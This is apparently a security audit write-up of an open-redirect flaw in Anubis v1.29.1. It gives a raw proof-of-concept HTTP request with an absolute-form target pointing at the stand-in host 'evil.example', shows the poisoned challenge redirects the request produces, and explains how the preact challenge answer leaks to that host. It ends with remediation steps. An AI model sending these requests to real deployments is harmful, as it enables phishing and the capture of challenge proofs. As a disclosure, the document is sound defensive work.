# Anubis v1.29.1: Additional Findings 5 (Absolute-Form Request Target Poisons Challenge Redirects)

Companion to:

* [anubis-challenge-policy-binding.md](anubis-challenge-policy-binding.md)
* [anubis-additional-findings.md](anubis-additional-findings.md)
* [anubis-additional-findings-2.md](anubis-additional-findings-2.md)
* [anubis-additional-findings-3.md](anubis-additional-findings-3.md)
* [anubis-additional-findings-4.md](anubis-additional-findings-4.md)

Target: `TecharoHQ/anubis` `v1.29.1` (`1b50fc19`). Verified against an isolated
copy at `/tmp/opencode/anubis-audit` with temporary Go tests; the target
checkout was left untouched.

| # | Finding | Severity | Preconditions |
|---|---|---|---|
| 1 | An HTTP/1.1 absolute-form request target makes `metarefresh`/`preact` challenge pages redirect to an attacker-chosen origin, bypassing `--redirect-domains` | Medium (open redirect / redirect-allowlist bypass; preact also sends the computed challenge answer to that origin) | A rule selects the `metarefresh` or `preact` challenge (the default policy ships `metarefresh` for `mild-suspicion`); Anubis accepts an absolute-form request target on the HTTP hop reaching it (normal `net/http` behavior) |

## Summary

`metarefresh` and `preact` build the `pass-challenge` URL with:

```go
u, err := r.URL.Parse(anubis.BasePrefix + "/.within.website/x/cmd/anubis/api/pass-challenge")
```

(`lib/challenge/metarefresh/metarefresh.go:31`,
`lib/challenge/preact/preact.go:52`).

That only produces a relative URL when the incoming request's `r.URL` is
origin-form, as browsers send to an origin server. Go's `net/http` server also
accepts HTTP/1.1 **absolute-form** request targets
(`GET http://evil.example/protected HTTP/1.1`). For such a request
`r.URL.Scheme` and `r.URL.Host` are populated from the request target. Calling
`r.URL.Parse("/.../pass-challenge")` therefore inherits that authority and
returns an absolute URL on the attacker's origin:

```text
GET http://evil.example/protected HTTP/1.1
Host: allowed.example
...
```

produces a challenge page whose refresh target is:

```text
http://evil.example/.within.website/x/cmd/anubis/api/pass-challenge?...&redir=http%3A%2F%2Fevil.example%2Fprotected
```

No `validateRedirect` or `--redirect-domains` check is applied to the
generated challenge endpoint: the redirect-allowlist is only consulted after a
client submits `redir` to `pass-challenge`. In this flow the client has already
been sent to the attacker origin by the challenge page itself.

The `metarefresh` implementation uses the poisoned URL in both its possible
delivery mechanisms:

* `<meta http-equiv="refresh" content="2; url=http://evil.example/...">`
  when `showMeta` is true;
* the `Refresh: 2; url=http://evil.example/...` response header when
  `showMeta` is false (`metarefresh.go:44-46`).

`preact` embeds the poisoned URL in `preact_info.redir` (`preact.go:57-64`).
Its browser script navigates to `state.redir` and appends the computed
`result` query parameter (`lib/challenge/preact/js/app.tsx:66-68`), so the
browser not only leaves the Anubis origin but also sends the challenge answer
for that challenge ID to the attacker-chosen host.

## Preconditions and distinctness

* Anubis must be reachable by a hop that can pass an absolute-form HTTP/1.1
  request target to Go's `net/http` server. This is normal for a directly
  reachable Go server, an HTTP forward-proxy deployment, and any front end
  configured to preserve absolute-form targets. A standard reverse proxy that
  rewrites requests to origin-form hides the issue, but Anubis itself does not
  reject or normalize the form.
* A policy rule must issue `metarefresh` or `preact`. The shipped
  `data/botPolicies.yaml` selects `metarefresh` for the `mild-suspicion`
  threshold.
* The configured `--redirect-domains` allowlist does not mitigate the issue.

This is distinct from the earlier redirect findings:

* The `constructRedirectURL` finding concerns `X-Forwarded-*` headers and
  subrequest status-only redirects (`lib/http.go:404-433`).
* Earlier `validateRedirect` review covers attacker-supplied `redir` values
  and the default empty allowlist. Here `redir` validation is never reached
  before the victim is sent to the attacker origin, and a non-empty
  `--redirect-domains` is bypassed.
* The OpenGraph findings concern the target fetch and path-prefix handling;
  this finding is in the challenge page URL construction for
  `metarefresh`/`preact`.

## Verified proof of concept

The isolated test constructed the server directly (the checkout's unbuilt
frontend assets make `lib.New` fail on unrelated WASM setup) with
`RedirectDomains: []string{"allowed.example"}`, and sent a raw HTTP/1.1 request
through a `net.Listener`:

```http
GET http://evil.example/protected HTTP/1.1
Host: allowed.example
User-Agent: test
X-Real-IP: 127.0.0.1
Connection: close
```

With a `metarefresh` challenge rule, the response was `HTTP/1.1 200 OK` and
contained:

```html
<meta http-equiv="refresh" content="2; url=http://evil.example/.within.website/x/cmd/anubis/api/pass-challenge?challenge=...&id=...&redir=http%3A%2F%2Fevil.example%2Fprotected">
```

A second run with the other `showMeta` branch produced the equivalent header:

```text
Refresh: 2; url=http://evil.example/.within.website/x/cmd/anubis/api/pass-challenge?...
```

With a `preact` challenge rule, the response contained:

```json
{"challenge":"...","difficulty":1,"redir":"http://evil.example/.within.website/x/cmd/anubis/api/pass-challenge?id=...&redir=http%3A%2F%2Fevil.example%2Fprotected"}
```

In all three outputs the authority is `evil.example`, while `Host` and the
configured redirect allowlist only contained `allowed.example`.

## Impact

* **Redirect allowlist bypass / open redirect:** a challenge-issuing request
  can make Anubis return a challenge page that automatically navigates the
  client to any attacker-chosen origin, even when `--redirect-domains` is
  configured to restrict redirects to trusted domains.
* **Phishing and challenge-answer interception:** `preact` sends the computed
  `result` (and the challenge ID in the URL) to the attacker-chosen host. The
  attacker can then redeem the captured proof against Anubis, or simply serve
  attacker-controlled content from the trusted Anubis origin transition.

## Remediation

1. Reject or normalize absolute-form request targets at the HTTP boundary
   before policy evaluation and challenge rendering. For example, in the
   server handler reject `r.URL.IsAbs()` (or clear `Scheme`, `Host`, and
   `User` while preserving `Path`/`RawQuery` if proxy-form support is
   intentional). Keep `r.Host` for virtual-host and cookie semantics.
2. Build internal challenge URLs from a relative path only, not by resolving
   against an untrusted absolute request URL:

   ```go
   u := url.URL{Path: anubis.BasePrefix + "/.within.website/x/cmd/anubis/api/pass-challenge"}
   ```

   Avoid inheriting `r.URL.Scheme`, `r.URL.Host`, or `r.URL.User`.
3. As defense in depth, assert that the generated challenge redirect is a
   same-origin relative URL (or, if absolute URLs are required, validate its
   host against `RedirectDomains`/`PublicUrl`) before placing it in `Refresh`
   headers, meta refresh tags, or `preact_info`.
4. Add a regression test sending an absolute-form HTTP/1.1 request through a
   raw TCP connection and asserting that the challenge page contains only a
   relative `pass-challenge` URL.
